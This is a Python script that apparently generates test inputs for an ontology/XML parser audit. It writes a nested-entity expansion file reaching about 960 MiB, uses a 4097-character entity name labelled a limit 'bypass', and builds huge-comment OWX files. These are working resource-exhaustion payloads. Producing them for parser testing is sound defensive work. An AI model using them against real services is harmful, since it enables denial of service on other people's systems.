#!/usr/bin/env python3
"""Generate the multi-megabyte XML witnesses tested by Agent a33 (W04, W05, W05b, W05c)."""
import sys
from pathlib import Path

OWL = "http://www.w3.org/2002/07/owl#"
RDF = "http://www.w3.org/1999/02/22-rdf-syntax-ns#"

out = Path(sys.argv[1] if len(sys.argv) > 1 else ".")
out.mkdir(parents=True, exist_ok=True)

long_name = "a" * 4097
def make_4097(n_refs, iri):
    dtd = (
        f'  <!ENTITY d0 "{"B" * 4096}">\n'
        '  <!ENTITY d1 "&d0;&d0;&d0;&d0;">\n'
        '  <!ENTITY d2 "&d1;&d1;&d1;&d1;">\n'
        '  <!ENTITY d3 "&d2;&d2;&d2;&d2;">\n'
        '  <!ENTITY d4 "&d3;&d3;&d3;&d3;">\n'
        f'  <!ENTITY {long_name} "&d4;&d4;&d4;&d4;">\n'
    )
    refs = f"&{long_name};" * n_refs
    return (
        f'<?xml version="1.0"?>\n<!DOCTYPE rdf:RDF [\n{dtd}]>\n'
        f'<rdf:RDF xmlns:rdf="{RDF}" xmlns:owl="{OWL}" xmlns:ex="{iri}#">\n'
        f'  <owl:Ontology rdf:about="{iri}"/>\n'
        f'  <owl:DatatypeProperty rdf:about="{iri}#p"/>\n'
        f'  <owl:NamedIndividual rdf:about="{iri}#i"><ex:p>{refs}</ex:p></owl:NamedIndividual>\n'
        f'</rdf:RDF>\n'
    )

(out / "W05_rdf_4097_bypass_960m.rdf").write_text(make_4097(240, "http://ex.org/w05"), encoding="utf-8")
(out / "W05b_owx_20mib_prolog_comment.owx").write_text(
    f'<?xml version="1.0"?>\n<!-- {"x" * (20 * 1024 * 1024)} -->\n'
    f'<Ontology xmlns="{OWL}" ontologyIRI="http://ex.org/w05b"><Declaration><Class IRI="http://ex.org/w05b#A"/></Declaration></Ontology>\n',
    encoding="utf-8")
(out / "W05c_owx_as_owl_4_1mib_comment.owl").write_text(
    f'<?xml version="1.0"?>\n<!-- {"x" * (4 * 1024 * 1024 + 10000)} -->\n'
    f'<Ontology xmlns="{OWL}" ontologyIRI="http://ex.org/w05c"><Declaration><Class IRI="http://ex.org/w05c#A"/></Declaration></Ontology>\n',
    encoding="utf-8")
print("Generated W05 (960 MiB bypass), W05b (20 MiB OWX prolog), W05c (4.1 MiB OWX-as-.owl mis-sniff) in", out)
